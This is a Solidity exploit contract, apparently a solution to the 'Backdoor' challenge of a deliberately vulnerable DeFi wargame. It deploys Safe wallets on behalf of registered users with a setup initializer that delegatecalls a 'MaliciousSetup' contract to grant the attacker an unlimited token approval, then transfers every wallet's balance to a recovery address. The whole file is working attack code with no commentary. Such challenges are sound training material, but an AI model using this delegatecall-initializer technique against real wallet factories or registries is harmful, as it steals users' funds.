// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Safe} from "../../lib/safe-smart-account/contracts/Safe.sol";
import {SafeProxyFactory} from "../../lib/safe-smart-account/contracts/proxies/SafeProxyFactory.sol";
import {WalletRegistry} from "../../src/backdoor/WalletRegistry.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";

contract MaliciousSetup {
    function approveToken(address token, address spender) external {
        (bool ok,) = token.call(abi.encodeWithSignature("approve(address,uint256)", spender, type(uint256).max));
        require(ok, "approve failed");
    }
}

contract BackdoorAttacker {
    DamnValuableToken token;
    WalletRegistry walletRegistry;
    address recovery;

    constructor(
        address _walletFactory,
        address _walletRegistry,
        address _singletonCopy,
        address _token,
        address[] memory _users,
        address _recovery
    ) {
        token = DamnValuableToken(_token);
        walletRegistry = WalletRegistry(_walletRegistry);
        recovery = _recovery;

        MaliciousSetup maliciousSetup = new MaliciousSetup();

        for (uint256 i = 0; i < _users.length; i++) {
            address[] memory owners = new address[](1);
            owners[0] = _users[i];

            bytes memory approveData = abi.encodeWithSignature(
                "approveToken(address,address)",
                address(token),
                address(this)
            );

            bytes memory initializer = abi.encodeWithSelector(
                Safe.setup.selector,
                owners,
                1,
                address(maliciousSetup),
                approveData,
                address(0),
                address(0),
                0,
                address(0)
            );

            SafeProxyFactory(_walletFactory).createProxyWithCallback(
                _singletonCopy,
                initializer,
                i,
                walletRegistry
            );

            address wallet = address(walletRegistry.wallets(_users[i]));
            token.transferFrom(wallet, recovery, token.balanceOf(wallet));
        }
    }
}
